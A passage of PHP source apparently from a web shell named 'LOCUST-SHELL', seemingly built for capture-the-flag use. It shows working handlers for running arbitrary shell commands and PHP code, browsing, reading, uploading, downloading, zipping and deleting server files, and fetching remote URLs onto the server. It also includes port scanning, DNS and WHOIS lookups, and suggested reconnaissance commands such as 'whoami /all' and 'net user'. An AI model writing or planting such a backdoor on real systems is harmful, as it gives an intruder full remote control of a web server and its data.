    if (!$parts || !isset($parts['scheme'], $parts['host']) || !in_array(strtolower($parts['scheme']), array('http', 'https'), true)) { api_fail(400, 'invalid_url', 'Invalid URL.'); }
    if (strtolower($parts['scheme']) === 'https' && !in_array('https', stream_get_wrappers(), true)) { api_fail(503, 'https_unavailable', 'HTTPS unavailable.'); }
    $method = strtoupper($method);
    $lines = array(); $seen = array();
    foreach ($headers as $header) {
        if (!is_string($header) || strpos($header, "\r") !== false || strpos($header, "\n") !== false || strpos($header, ':') === false) { api_fail(400, 'invalid_header', 'Invalid header.'); }
        list($name, $value) = explode(':', $header, 2);
        $name = trim($name);
        if ($name === '' || !preg_match('/^[A-Za-z0-9!#$%&\'*+.^_`|~-]+$/', $name)) { api_fail(400, 'invalid_header', 'Invalid header.'); }
        $seen[strtolower($name)] = true;
        $lines[] = $name . ': ' . trim($value);
    }
    if (!isset($seen['user-agent'])) { $lines[] = 'User-Agent: LOCUST-SHELL'; }
    if (!isset($seen['accept'])) { $lines[] = 'Accept: */*'; }
    if (!isset($seen['connection'])) { $lines[] = 'Connection: close'; }
    $options = array(
        'http' => array('method' => $method, 'header' => implode("\r\n", $lines), 'timeout' => $timeout, 'ignore_errors' => true, 'follow_location' => 1, 'max_redirects' => 5, 'protocol_version' => 1.1),
        'ssl' => array('verify_peer' => true, 'verify_peer_name' => true),
    );
    if ($body !== null && $body !== '' && in_array($method, array('POST', 'PUT', 'DELETE'), true)) { $options['http']['content'] = $body; }
    $handle = null;
    if ($saveTo !== null) {
        if (!available_path($saveTo)) { api_fail(409, 'destination_exists', 'Destination exists.'); }
        $handle = @fopen($saveTo, 'wb');
        if (!$handle) { api_fail(500, 'save_failed', 'Save failed.'); }
    }
    $started = microtime(true);
    $stream = @fopen($url, 'rb', false, stream_context_create($options));
    if (!$stream) {
        if ($handle) { fclose($handle); @unlink($saveTo); }
        $error = error_get_last();
        api_fail(502, 'request_failed', 'Request failed: ' . (isset($error['message']) ? $error['message'] : 'connection error'));
    }
    stream_set_timeout($stream, $timeout);
    $status = 0; $statusText = ''; $responseHeaders = array();
    foreach ($http_response_header ?? array() as $line) {
        if (preg_match('~^HTTP/\S+\s+(\d{3})\s*(.*)$~', $line, $match)) { $status = (int)$match[1]; $statusText = trim($match[2]); $responseHeaders = array(); }
        elseif (strpos($line, ':') !== false) { list($key, $value) = explode(':', $line, 2); $responseHeaders[trim($key)] = trim($value); }
    }
    $limit = $saveTo !== null ? 33554432 : 1048576;
    $received = 0; $buffer = ''; $truncated = false;
    while (!feof($stream)) {
        $chunk = fread($stream, 65536);
        if ($chunk === false || $chunk === '') { break; }
        if ($received + strlen($chunk) > $limit) { $truncated = true; break; }
        $received += strlen($chunk);
        if ($handle) { fwrite($handle, $chunk); } else { $buffer .= $chunk; }
    }
    $timedOut = !empty(stream_get_meta_data($stream)['timed_out']);
    fclose($stream);
    if ($handle) {
        fclose($handle);
        if ($truncated) { @unlink($saveTo); api_fail(413, 'response_too_large', 'Response too large.'); }
    }
    return array('url' => $url, 'method' => $method, 'status' => $status, 'status_text' => $statusText, 'headers' => $responseHeaders, 'body' => $handle ? null : $buffer, 'body_bytes' => $received, 'truncated' => $truncated, 'timed_out' => $timedOut, 'saved_path' => $handle ? $saveTo : null, 'elapsed_ms' => (int)round((microtime(true) - $started) * 1000));
}

function tool_dns_lookup($host, $type) {
    $host = trim((string)$host);
    if ($host === '' || strlen($host) > 255 || !preg_match('/^[A-Za-z0-9._:\-\[\]]+$/', $host)) { api_fail(400, 'invalid_host', 'Enter a hostname or IP address.'); }
    $constants = array('A' => 'DNS_A', 'AAAA' => 'DNS_AAAA', 'MX' => 'DNS_MX', 'NS' => 'DNS_NS', 'TXT' => 'DNS_TXT', 'CNAME' => 'DNS_CNAME', 'SOA' => 'DNS_SOA');
    $map = array();
    foreach ($constants as $label => $constant) { if (defined($constant)) { $map[$label] = constant($constant); } }
    $wanted = $type === 'ALL' ? array_keys($map) : (isset($map[$type]) ? array($type) : array());
    $records = array();
    if (function_exists('dns_get_record')) {
        foreach ($wanted as $name) {
            $found = @dns_get_record($host, $map[$name]);
            if (!is_array($found)) { continue; }
            foreach ($found as $record) { if (count($records) >= 200) { break 2; } $records[] = $record; }
        }
    }
    $resolved = function_exists('gethostbyname') ? @gethostbyname($host) : false;
    $ip = filter_var($host, FILTER_VALIDATE_IP) ? $host : (($resolved !== false && $resolved !== $host) ? $resolved : null);
    $reverse = null;
    if ($ip !== null && function_exists('gethostbyaddr')) { $name = @gethostbyaddr($ip); if (is_string($name) && $name !== '' && $name !== $ip) { $reverse = $name; } }
    return array('host' => $host, 'type' => $type, 'records' => $records, 'record_count' => count($records), 'resolved_ip' => $ip, 'reverse_hostname' => $reverse);
}

function tool_port_check($host, $ports, $timeout) {
    if (!function_exists('fsockopen')) { api_fail(503, 'port_check_unavailable', 'Port check unavailable: fsockopen is disabled.'); }
    $host = trim((string)$host);
    if ($host === '' || strlen($host) > 255 || !preg_match('/^[A-Za-z0-9._:\-\[\]]+$/', $host)) { api_fail(400, 'invalid_host', 'Enter a hostname or IP address.'); }
    $results = array(); $open = 0;
    foreach ($ports as $port) {
        $started = microtime(true); $errno = 0; $errstr = '';
        $socket = @fsockopen($host, (int)$port, $errno, $errstr, $timeout);
        $isOpen = $socket !== false;
        if ($socket) { fclose($socket); }
        if ($isOpen) { $open++; }
        $results[] = array('port' => (int)$port, 'open' => $isOpen, 'error' => $isOpen ? null : ($errstr !== '' ? $errstr : 'Connection failed'), 'elapsed_ms' => (int)round((microtime(true) - $started) * 1000));
    }
    return array('host' => $host, 'timeout' => $timeout, 'results' => $results, 'open_count' => $open, 'closed_count' => count($results) - $open);
}

function tool_whois_query($server, $query) {
    if (!function_exists('fsockopen')) { api_fail(503, 'whois_unavailable', 'WHOIS unavailable: fsockopen is disabled.'); }
    $errno = 0; $errstr = '';
    $socket = @fsockopen($server, 43, $errno, $errstr, 10);
    if (!$socket) { api_fail(502, 'whois_unreachable', 'Could not connect to ' . $server . ': ' . ($errstr !== '' ? $errstr : 'connection failed')); }
    stream_set_timeout($socket, 10);
    fwrite($socket, $query . "\r\n");
    $text = '';
    while (!feof($socket) && strlen($text) < 262144) { $chunk = fread($socket, 8192); if ($chunk === false || $chunk === '') { break; } $text .= $chunk; }
    fclose($socket);
    return $text;
}

function tool_whois($query, $server) {
    $query = trim((string)$query);
    if ($query === '' || strlen($query) > 255 || !preg_match('/^[A-Za-z0-9._:\-]+$/', $query)) { api_fail(400, 'invalid_query', 'Enter a domain name or IP address.'); }
    $server = trim((string)$server);
    if ($server === '') { $server = 'whois.iana.org'; }
    if (!preg_match('/^[A-Za-z0-9.\-]+$/', $server)) { api_fail(400, 'invalid_server', 'Invalid whois server.'); }
    $text = tool_whois_query($server, $query);
    $referral = null;
    if (preg_match('/^whois:\s*(\S+)\s*$/mi', $text, $match)) { $referral = strtolower($match[1]); }
    if ($referral !== null && $referral !== strtolower($server) && preg_match('/^[a-z0-9.\-]+$/', $referral)) {
        $second = tool_whois_query($referral, $query);
        if ($second !== '') { $text = $second; $server = $referral; }
    }
    return array('query' => $query, 'server' => $server, 'referral' => $referral, 'text' => $text, 'bytes' => strlen($text));
}

function tool_hash($algorithm, $source, $text, $path) {
    if (!in_array($algorithm, array('md5', 'sha1', 'sha256', 'sha512', 'crc32b'), true)) { api_fail(400, 'invalid_algorithm', 'Unsupported algorithm.'); }
    if ($source === 'file') {
        if (!is_file($path) || !is_readable($path)) { api_fail(404, 'file_unavailable', 'File not found or unreadable.'); }
        $hash = @hash_file($algorithm, $path);
        if ($hash === false) { api_fail(500, 'hash_failed', 'Could not hash the file.'); }
        return array('algorithm' => $algorithm, 'source' => 'file', 'path' => $path, 'hash' => $hash, 'size' => (int)filesize($path));
    }
    return array('algorithm' => $algorithm, 'source' => 'text', 'hash' => hash($algorithm, (string)$text), 'size' => strlen((string)$text));
}

function tool_transform($operation, $text) {
    $text = (string)$text;
    switch ($operation) {
        case 'base64_encode': $output = base64_encode($text); break;
        case 'base64_decode': $output = base64_decode($text, true); if ($output === false) { api_fail(400, 'invalid_base64', 'Invalid base64 input.'); } break;
        case 'url_encode': $output = urlencode($text); break;
        case 'url_decode': $output = urldecode($text); break;
        case 'hex_encode': $output = bin2hex($text); break;
        case 'hex_decode': if (strlen($text) % 2 !== 0 || !ctype_xdigit($text)) { api_fail(400, 'invalid_hex', 'Invalid hexadecimal input.'); } $output = hex2bin($text); break;
        case 'html_entities': $output = htmlspecialchars($text, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); break;
        case 'json_pretty': case 'json_minify':
            $decoded = json_decode($text, true);
            if ($decoded === null && strtolower(trim($text)) !== 'null') { api_fail(400, 'invalid_json', 'Invalid JSON input: ' . json_last_error_msg()); }
            $flags = JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE;
            if ($operation === 'json_pretty') { $flags |= JSON_PRETTY_PRINT; }
            $output = json_encode($decoded, $flags);
            if ($output === false) { api_fail(500, 'encode_failed', 'Could not encode the result: ' . json_last_error_msg()); }
            break;
        default: api_fail(400, 'invalid_operation', 'Unsupported operation.');
    }
    return array('operation' => $operation, 'input_bytes' => strlen($text), 'output' => $output, 'output_bytes' => strlen($output));
}

function api_validate($value, $schema, $label = 'arguments') {
    $type = $schema['type'];
    if ($type === 'object') {
        if (!is_object($value)) { api_fail(400, 'invalid_arguments', $label . ' must be an object.'); }
        $fields = get_object_vars($value);
        $properties = (array)($schema['properties'] ?? array());
        foreach ($schema['required'] ?? array() as $key) { if (!array_key_exists($key, $fields)) api_fail(400,'invalid_arguments','Missing ' . $label . '.' . $key); }
        foreach ($fields as $key => $field) {
            if (!array_key_exists($key, $properties)) { api_fail(400,'invalid_arguments','Unknown field: ' . $label . '.' . $key); }
            $fields[$key] = api_validate($field, $properties[$key], $label . '.' . $key);
        }
        foreach ($properties as $key => $property) { if (!array_key_exists($key, $fields) && array_key_exists('default', $property)) $fields[$key] = $property['default']; }
        return $fields;
    }
    if ($type === 'array') {
        if (!is_array($value) || count($value) < ($schema['minItems'] ?? 0) || count($value) > ($schema['maxItems'] ?? PHP_INT_MAX)) { api_fail(400,'invalid_arguments','Invalid list length: ' . $label); }
        foreach ($value as $key => $item) { $value[$key] = api_validate($item, $schema['items'], $label . '[' . $key . ']'); }
        return $value;
    }
    if (($type === 'string' && !is_string($value)) || ($type === 'integer' && !is_int($value)) || ($type === 'boolean' && !is_bool($value))) { api_fail(400,'invalid_arguments','Wrong type: ' . $label); }
    if ($type === 'string' && (strpos($value,"\0") !== false || strlen($value) < ($schema['minLength'] ?? 0) || strlen($value) > ($schema['maxLength'] ?? PHP_INT_MAX) || (isset($schema['pattern']) && preg_match('~' . $schema['pattern'] . '~D', $value) !== 1))) { api_fail(400,'invalid_arguments','Invalid string: ' . $label); }
    if ($type === 'integer' && ($value < ($schema['minimum'] ?? PHP_INT_MIN) || $value > ($schema['maximum'] ?? PHP_INT_MAX))) { api_fail(400,'invalid_arguments','Out of range: ' . $label); }
    if (isset($schema['enum']) && !in_array($value,$schema['enum'],true)) { api_fail(400,'invalid_arguments','Unsupported value: ' . $label); }
    if (array_key_exists('const',$schema) && $value !== $schema['const']) { api_fail(400,'invalid_arguments','Explicit confirmation required: ' . $label); }
    return $value;
}

function api_input() {
    $contentType = strtolower(trim(explode(';', $_SERVER['CONTENT_TYPE'] ?? '')[0]));
    if ($contentType !== 'application/json') { api_fail(415,'unsupported_media_type','Unsupported media type.'); }
    $raw = file_get_contents('php://input', false, null, 0, 8388609);
    if (strlen($raw) > 8388608) { api_fail(413,'request_too_large','Request too large.'); }
    try { return json_decode($raw, false, 32, JSON_THROW_ON_ERROR); }
    catch (JsonException $error) { api_fail(400,'invalid_json','Malformed JSON request.'); }
}

function api_path($path) {
    $absolute = preg_match('~^(?:[A-Za-z]:[\\\\/]|/|\\\\)~', $path) === 1;
    return $absolute ? $path : dirname(__FILE__) . DIRECTORY_SEPARATOR . $path;
}

function api_directory($path = null) {
    $real = realpath($path === null ? dirname(__FILE__) : api_path($path));
    if ($real === false || !is_dir($real)) { api_fail(404,'directory_unavailable','Directory not found or unavailable.'); }
    return $real;
}

function api_file_data($path, $mime = 'application/octet-stream') {
    if (!is_file($path) || !is_readable($path)) { api_fail(404,'file_unavailable','File not found or unreadable.'); }
    $handle = @fopen($path, 'rb');
    if (!$handle) { api_fail(404,'file_unavailable','File not found or unreadable.'); }
    $bytes = fread($handle, 1048577); fclose($handle);
    if ($bytes === false) { api_fail(500,'read_failed','Read failed.'); }
    if (strlen($bytes) > 1048576) { api_fail(413,'result_too_large','Result too large.'); }
    return array('path'=>$path,'name'=>basename($path),'mime_type'=>$mime,'size'=>strlen($bytes),'revision'=>hash('sha256',$bytes),'encoding'=>'base64','content'=>base64_encode($bytes));
}

function archive_directory($path) {
    if (!class_exists('ZipArchive')) { api_fail(503,'zip_unavailable','ZIP unavailable.'); }
    $real = realpath($path);
    if (!$real || !is_dir($real) || is_link($path)) { api_fail(404,'directory_unavailable','Directory unavailable.'); }
    $destination = dirname($real) . '/' . basename($real) . '.zip';
    if (!available_path($destination)) { api_fail(409,'destination_exists','ZIP destination already exists.'); }
    $zip = new ZipArchive();
    if ($zip->open($destination, ZipArchive::CREATE | ZipArchive::EXCL) !== true) { api_fail(500,'zip_failed','Could not create ZIP.'); }
    $ok = $zip->addEmptyDir(basename($real)) && zip_directory($zip,$real,basename($real));
    $closed = $zip->close();
    if (!$ok || !$closed) { @unlink($destination); api_fail(500,'zip_failed','ZIP failed.'); }
    return $destination;
}

function extract_archive($path) {
    if (!class_exists('ZipArchive')) { api_fail(503,'zip_unavailable','ZIP unavailable.'); }
    if (!is_file($path)) { api_fail(404,'file_unavailable','Archive not found.'); }
    $destination = dirname($path) . '/' . pathinfo($path,PATHINFO_FILENAME) . '-extracted';
    if (!available_path($destination)) { api_fail(409,'destination_exists','Extraction destination already exists.'); }
    $zip = new ZipArchive();
    if ($zip->open($path) !== true) { api_fail(400,'invalid_archive','Could not open ZIP archive.'); }
    $valid = $zip->numFiles <= 5000; $bytes = 0;
    for ($i=0; $i<$zip->numFiles && $valid; $i++) {
        $entry = $zip->statIndex($i); $name = str_replace('\\','/',$entry['name']); $bytes += $entry['size'];
        $system=0; $attributes=0; $zip->getExternalAttributesIndex($i,$system,$attributes);
        $valid = $name !== '' && strpos($name,"\0") === false && $name[0] !== '/' && strpos($name,':') === false && !in_array('..',explode('/',$name),true) && (($attributes>>16)&0170000) !== 0120000 && $bytes <= 104857600;
    }
    if (!$valid) { $zip->close(); api_fail(400,'unsafe_archive','Unsafe archive.'); }
    $ok = @mkdir($destination) && $zip->extractTo($destination); $zip->close();
    if (!$ok) { api_fail(500,'extract_failed','Extraction failed.'); }
    return $destination;
}

function selected_archive($directory, $paths) {
    if (!class_exists('ZipArchive')) { api_fail(503,'zip_unavailable','ZIP unavailable.'); }
    $temporary = @tempnam(panel_temp_dir(),'ctf-selected-');
    if (!$temporary) { api_fail(500,'zip_failed','ZIP failed.'); }
    register_shutdown_function(function() use ($temporary) { @unlink($temporary); });
    $zip = new ZipArchive();
    if ($zip->open($temporary,ZipArchive::OVERWRITE) !== true) { api_fail(500,'zip_failed','ZIP failed.'); }
    $ok=true; $entries=0; $bytes=0; $names=array();
    foreach (array_unique($paths) as $path) {
        $real=realpath($path); $name=$real ? basename($real) : ''; $key=DIRECTORY_SEPARATOR==='\\' ? strtolower($name) : $name;
        $parent=$real ? realpath(dirname($real)) : false;
        $sameParent=DIRECTORY_SEPARATOR==='\\' ? strcasecmp((string)$parent,$directory)===0 : $parent===$directory;
        if (!$real || is_link($path) || !$sameParent || isset($names[$key]) || strpbrk($name,'\\/:')!==false || !selected_zip_entry($zip,$real,$name,$entries,$bytes)) { $ok=false; break; }
        $names[$key]=true;
    }
    $closed=$zip->close();
    if (!$ok || !$closed) { api_fail(400,'invalid_selection','Invalid selection.'); }
    return $temporary;
}

function terminal_result($command, $directory) {
    $command=trim($command);
    if ($command==='') { api_fail(400,'empty_command','Empty command.'); }
    if (preg_match('/^cd(?:\s+((?:\/d\s+)?(?:"[^"]*"|\'[^\']*\'|[^;&|<>\r\n]*)))?$/i',$command,$match)) {
        $target=isset($match[1]) ? trim($match[1]) : '';
        if (DIRECTORY_SEPARATOR==='\\' && strncasecmp($target,'/d ',3)===0) $target=trim(substr($target,3));
        if (strlen($target)>=2 && (($target[0]==='"' && substr($target,-1)==='"') || ($target[0]==="'" && substr($target,-1)==="'"))) $target=substr($target,1,-1);
        if ($target==='' || $target==='~') $target=getenv('HOME') ?: (getenv('USERPROFILE') ?: $directory);
        $absolute=substr($target,0,1)==='/' || substr($target,0,1)==='\\' || (strlen($target)>1 && $target[1]===':');
        $real=realpath($absolute ? $target : $directory . '/' . $target);
        return $real!==false && is_dir($real) ? array('output'=>'[Changed directory to ' . $real . ']','cwd'=>$real,'exit_code'=>0,'timed_out'=>false) : array('output'=>'cd: no such directory: ' . $target,'cwd'=>$directory,'exit_code'=>1,'timed_out'=>false);
    }
    $result=try_exec($command,$directory); $result['cwd']=$directory; return $result;
}

function api_upload_files($directory, $files) {
    $results=array(); $limit=ini_bytes(ini_get('upload_max_filesize'));
    if (count($files)>(int)ini_get('max_file_uploads')) { api_fail(400,'too_many_files','Server file-count limit exceeded.'); }
    foreach ($files as $file) {
        $name=$file['name']; $result=array('name'=>$name,'ok'=>false);
        if ($name==='.' || $name==='..' || strpbrk($name,'\\/:')!==false) { $result['error']='Invalid filename.'; }
        else {
            $content=base64_decode($file['data_base64'],true); $destination=$directory . '/' . $name;
            if ($content===false) $result['error']='Invalid base64 data.';
            elseif ($limit>0 && strlen($content)>$limit) $result['error']='File exceeds the server per-file upload limit.';
            elseif (!available_path($destination)) $result['error']='Destination already exists; not overwritten.';
            else {
                $handle=@fopen($destination,'x+b');
                if (!$handle) $result['error']='Cannot create destination.';
                else { $written=fwrite($handle,$content); fclose($handle); $result['ok']=$written===strlen($content); if (!$result['ok']) { @unlink($destination); $result['error']='Could not write the complete file; incomplete upload removed.'; } else $result['path']=$destination; }
            }
        }
        $results[]=$result;
    }
    return array('ok'=>!in_array(false,array_column($results,'ok'),true),'results'=>$results);
}

function evaluate_api_php($code) {
    foreach (array('proc_open', 'proc_get_status', 'proc_close') as $required) {
        if (!function_exists($required)) { api_fail(503,'evaluation_unavailable','Evaluation unavailable: ' . $required . ' is disabled.'); }
    }
    $scriptPath=@tempnam(panel_temp_dir(),'ctf-evaluate-');
    $resultPath=@tempnam(panel_temp_dir(),'ctf-result-');
    if (!$scriptPath || !$resultPath) { if ($scriptPath) @unlink($scriptPath); if ($resultPath) @unlink($resultPath); api_fail(500,'evaluation_failed','Cannot create evaluation files.'); }
    register_shutdown_function(function() use ($scriptPath,$resultPath) { @unlink($scriptPath); @unlink($resultPath); });
    $template=<<<'PHP'
<?php
$output=''; $truncated=false; $completed=false; $failure=null;
ob_start(function($chunk) use (&$output,&$truncated) { $remaining=max(0,1048576-strlen($output)); if (strlen($chunk)>$remaining) $truncated=true; $output.=substr($chunk,0,$remaining); return ''; },8192);
register_shutdown_function(function() use (&$output,&$truncated,&$completed,&$failure) {
    while (ob_get_level()>0) ob_end_flush();
    $last=error_get_last();
    if (!$completed && $failure===null) $failure=$last && in_array($last['type'],array(E_ERROR,E_PARSE,E_CORE_ERROR,E_COMPILE_ERROR),true) ? $last['message'] : 'PHP evaluation exited before returning.';
    file_put_contents(__RESULT__,json_encode(array('ok'=>$failure===null,'output'=>$output,'error'=>$failure,'truncated'=>$truncated),JSON_INVALID_UTF8_SUBSTITUTE));
});
try { eval(__CODE__); $completed=true; } catch (Throwable $error) { $failure=$error->getMessage(); $completed=true; }
PHP;
    $script=str_replace(array('__RESULT__','__CODE__'),array(var_export($resultPath,true),var_export($code,true)),$template);
    if (@file_put_contents($scriptPath,$script)!==strlen($script)) api_fail(500,'evaluation_failed','Cannot write the evaluation script.');
    $extension=class_exists('ZipArchive') ? ' -d extension_dir=' . escapeshellarg(ini_get('extension_dir')) . ' -d extension=zip' : '';
    $execution=run_raw_cmd(escapeshellarg(PHP_BINARY) . ' -n -d display_errors=0 -d log_errors=0' . $extension . ' ' . escapeshellarg($scriptPath),dirname(__FILE__));
    $raw=@file_get_contents($resultPath,false,null,0,4194305);
    $result=$raw!==false && strlen($raw)<=4194304 ? json_decode($raw,true) : null;
    @unlink($scriptPath); @unlink($resultPath);
    if (!is_array($result) || !isset($result['ok'],$result['output'],$result['truncated'])) return array('ok'=>false,'output'=>'','error'=>$execution['timed_out'] ? 'PHP evaluation exceeded 30 seconds.' : 'PHP evaluation stopped without a result.','truncated'=>false,'exit_code'=>$execution['exit_code'],'timed_out'=>$execution['timed_out']);
    $result['exit_code']=$execution['exit_code']; $result['timed_out']=$execution['timed_out']; return $result;
}

function api_execute($name, $arguments) {
    global $TITLE,$VERSION,$TRASH_MAX_BYTES,$TRASH_MAX_ITEMS;
    $catalog=api_catalog();
    if (!isset($catalog[$name])) { api_fail(404,'unknown_tool','Unknown tool: ' . $name); }
    $args=api_validate($arguments,$catalog[$name]['inputSchema']);
    $path=isset($args['path']) ? api_path($args['path']) : null;
    switch ($name) {
        case 'system_info':
            return array('title'=>$TITLE,'version'=>$VERSION,'php'=>PHP_VERSION,'os'=>panel_uname(),'hostname'=>'locust','user'=>'locust','shell_directory'=>dirname(__FILE__),'server'=>$_SERVER['SERVER_SOFTWARE']??'unknown','server_ip'=>probe_server_ip(),'client_ip'=>probe_client_ip(),'disabled_functions'=>array_values(array_filter(array_map('trim',explode(',',(string)ini_get('disable_functions'))))),'safe_mode'=>false,'ram'=>probe_ram_info(),'disk'=>probe_disk_info(dirname(__FILE__)),'zip_available'=>class_exists('ZipArchive'),'command_available'=>function_exists('proc_open'),'evaluation_available'=>function_exists('proc_open'),'limits'=>array('json_request_bytes'=>8388608,'json_file_result_bytes'=>1048576,'command_seconds'=>30,'command_output_bytes'=>1048576,'upload_file_bytes'=>ini_bytes(ini_get('upload_max_filesize')),'upload_post_bytes'=>ini_bytes(ini_get('post_max_size')),'upload_files'=>(int)ini_get('max_file_uploads'),'archive_entries'=>5000,'archive_bytes'=>104857600),'terminal_shortcuts'=>DIRECTORY_SEPARATOR==='\\' ? array('dir','whoami /all','ipconfig /all','netstat -ano','tasklist','net user','systeminfo','php -v') : array('ls -la','id','uname -a','php -v'));
        case 'list_directory':
            $directory=api_directory($args['path']??null); $handle=@opendir($directory);
            if (!$handle) api_fail(403,'directory_unreadable','Cannot read this directory.');
            $items=array();
            while (($entry=readdir($handle))!==false) {
                if ($entry==='.' || $entry==='..' || ($args['filter']!=='' && stripos($entry,$args['filter'])===false)) continue;
                $full=$directory . DIRECTORY_SEPARATOR . $entry; $isDirectory=is_dir($full);
                $items[]=array('name'=>$entry,'path'=>$full,'is_directory'=>$isDirectory,'is_symlink'=>is_link($full),'hidden'=>$entry[0]==='.', 'size'=>$isDirectory ? null : (int)@filesize($full),'permissions'=>substr(sprintf('%o',@fileperms($full)),-4),'modified_at'=>@filemtime($full) ?: null,'icon'=>get_file_icon_info($entry,$isDirectory)['icon']);
            }
            closedir($handle);
            usort($items,function($a,$b) use ($args) {
                if ($a['is_directory']!==$b['is_directory']) return $a['is_directory'] ? -1 : 1;
                $key=array('size'=>'size','perm'=>'permissions','mtime'=>'modified_at','name'=>'name')[$args['sort']];
                $comparison=$key==='name' ? strnatcasecmp($a[$key],$b[$key]) : ($a[$key]<=>$b[$key]);
                if (!$comparison) $comparison=strcmp($a['name'],$b['name']);
                return $args['order']==='desc' ? -$comparison : $comparison;
            });
            $total=count($items); $pages=max(1,(int)ceil($total/$args['per_page'])); $page=min($args['page'],$pages);
            return array('path'=>$directory,'parent'=>dirname($directory),'items'=>array_slice($items,($page-1)*$args['per_page'],$args['per_page']),'total'=>$total,'page'=>$page,'pages'=>$pages,'per_page'=>$args['per_page'],'filter_scope'=>'directory');
        case 'read_file':
            $data=api_file_data($path); $content=base64_decode($data['content']);
            if (preg_match('//u',$content)===1 && strpos($content,"\0")===false) { $data['content']=$content; $data['encoding']='utf8'; }
            $data['editable']=!is_link($path); return $data;
        case 'download_file': return api_file_data($path);
        case 'preview_file':
            $preview=preview_info($path);
            if (!$preview) api_fail(415,'preview_unavailable','Preview unavailable.');
            $data=api_file_data($path,$preview['mime']); $data['preview_type']=$preview['type']; return $data;
        case 'write_file':
            if (!is_file($path) || is_link($path)) api_fail(404,'file_unavailable','File unavailable.');
            $revision=@hash_file('sha256',$path);
            if (!$revision || !hash_equals($revision,$args['revision'])) api_fail(409,'revision_conflict','Revision conflict.');
            $content=$args['encoding']==='base64' ? base64_decode($args['content'],true) : $args['content'];
            if ($content===false) api_fail(400,'invalid_base64','Invalid base64 content.');
            if (!write_file_content($path,$content)) api_fail(500,'save_failed','Save failed.');
            return array('path'=>$path,'revision'=>hash('sha256',$content),'size'=>strlen($content));
        case 'create_file': case 'create_directory': case 'touch_file':
            if ($name==='touch_file' && is_file($path) && !is_link($path)) $ok=@touch($path);
            else {
                if (!available_path($path)) api_fail(409,'destination_exists','Destination exists.');
                if ($name==='create_directory') $ok=@mkdir($path);
                else { $handle=@fopen($path,'x'); $ok=$handle!==false; if ($handle) fclose($handle); }
            }
            if (!$ok) api_fail(500,'create_failed','Create failed.');
            return array('path'=>$path);
        case 'create_directories':
            $results=array(); foreach (array_unique($args['paths']) as $item) { $full=api_path($item); $results[]=array('path'=>$full,'ok'=>@mkdir($full,0755,true)); }
            return array('ok'=>!in_array(false,array_column($results,'ok'),true),'results'=>$results);
        case 'copy_path': case 'move_path': case 'rename_path':
            $source=$name==='rename_path' ? $path : api_path($args['source']);
            if ($name==='rename_path') {
                if ($args['new_name']==='.' || $args['new_name']==='..' || strpbrk($args['new_name'],'\\/:')!==false) api_fail(400,'invalid_filename','Invalid filename.');
                $destination=dirname($source) . DIRECTORY_SEPARATOR . $args['new_name'];
            } else $destination=api_path($args['destination']);
            if (!copy_destination_valid($source,$destination)) api_fail(409,'invalid_destination','Invalid destination.');
            $ok=$name==='copy_path' ? copy_recursive($source,$destination) : @rename($source,$destination);
            if (!$ok) api_fail(500,'operation_failed','Operation failed.');
            return array('source'=>$source,'destination'=>$destination);
        case 'chmod_path':
            if (is_link($path) || !@chmod($path,octdec($args['mode']))) api_fail(500,'chmod_failed','Permission update failed.');
            return array('path'=>$path,'mode'=>$args['mode'],'scope'=>DIRECTORY_SEPARATOR==='\\' ? 'Windows read-only flag, not NTFS ACLs' : 'POSIX mode');
        case 'recycle_paths':
            $results=array();
            foreach (array_unique($args['paths']) as $item) {
                $full=api_path($item); $reason=''; $ok=recycle_path($full,$reason); $result=array('path'=>$full,'ok'=>$ok);
                if (!$ok) $result['error']=$reason;
                else { foreach (trash_items() as $trash) if ($trash['original']===(realpath(dirname($full)) . DIRECTORY_SEPARATOR . basename($full))) { $result['id']=$trash['id']; break; } }
                $results[]=$result;
            }
            return array('ok'=>!in_array(false,array_column($results,'ok'),true),'results'=>$results);
        case 'list_trash':
            $items=array(); foreach (trash_items() as $item) $items[]=array('id'=>$item['id'],'original'=>$item['original'],'deleted_at'=>$item['deleted_at'],'bytes'=>$item['bytes']);
            return array('items'=>$items,'used_bytes'=>array_sum(array_column($items,'bytes')),'max_bytes'=>$TRASH_MAX_BYTES,'max_items'=>$TRASH_MAX_ITEMS,'retention'=>'No automatic expiry; host temporary-storage cleanup can remove items.');
        case 'restore_trash':
            $item=trash_item($args['id']); if (!$item) api_fail(404,'trash_unavailable','Recycle Bin item unavailable.');
            $reason=''; if (!restore_trash($args['id'],$reason)) api_fail(409,'restore_failed',$reason);
            return array('id'=>$args['id'],'path'=>$item['original']);
        case 'purge_trash':
            $item=trash_item($args['id']); if (!$item) api_fail(404,'trash_unavailable','Recycle Bin item unavailable.');
            if (!delete_recursive($item['payload'])) api_fail(500,'purge_failed','Purge failed.');
            @unlink($item['directory'] . '/meta.json'); @rmdir($item['directory']); return array('id'=>$args['id'],'permanently_removed'=>true);
        case 'search_names': case 'search_contents':
            $directory=api_directory($args['path']??null); if (!is_readable($directory)) api_fail(403,'directory_unreadable','Cannot read the search directory.');
            $results=array(); $contentSearch=$name==='search_contents'; search_files($directory,$args['query'],$contentSearch,$results); $limit=$contentSearch ? 100 : 200;
            return array('path'=>$directory,'query'=>$args['query'],'matches'=>$results,'count'=>count($results),'limit'=>$limit,'limit_reached'=>count($results)===$limit);
        case 'create_zip': return array('path'=>archive_directory($path));
        case 'extract_zip': return array('path'=>extract_archive($path));
        case 'upload_files': return api_upload_files(api_directory($args['path']??null),$args['files']);
        case 'download_selected':
            $archive=selected_archive(api_directory($args['path']??null),array_map('api_path',$args['paths'])); $data=api_file_data($archive,'application/zip'); $data['name']='selected-files.zip'; unset($data['path']); return $data;
        case 'execute_command': return terminal_result($args['command'],api_directory($args['path']??null));
        case 'evaluate_php': return evaluate_api_php($args['code']);
        case 'http_request':
            return tool_http_request($args['url'],$args['method'],$args['headers']??array(),$args['body']??null,isset($args['save_to'])?api_path($args['save_to']):null,$args['timeout']);
        case 'dns_lookup': return tool_dns_lookup($args['host'],$args['type']);
        case 'port_check': return tool_port_check($args['host'],$args['ports'],$args['timeout']);
        case 'whois_lookup': return tool_whois($args['query'],$args['server']);
        case 'hash_data':
            if ($args['source']==='file' && !isset($args['path'])) api_fail(400,'invalid_arguments','path is required when source is file.');
            return tool_hash($args['algorithm'],$args['source'],$args['text']??'',$path);
        case 'transform_text': return tool_transform($args['operation'],$args['text']);
    }
}

function api_routes() {
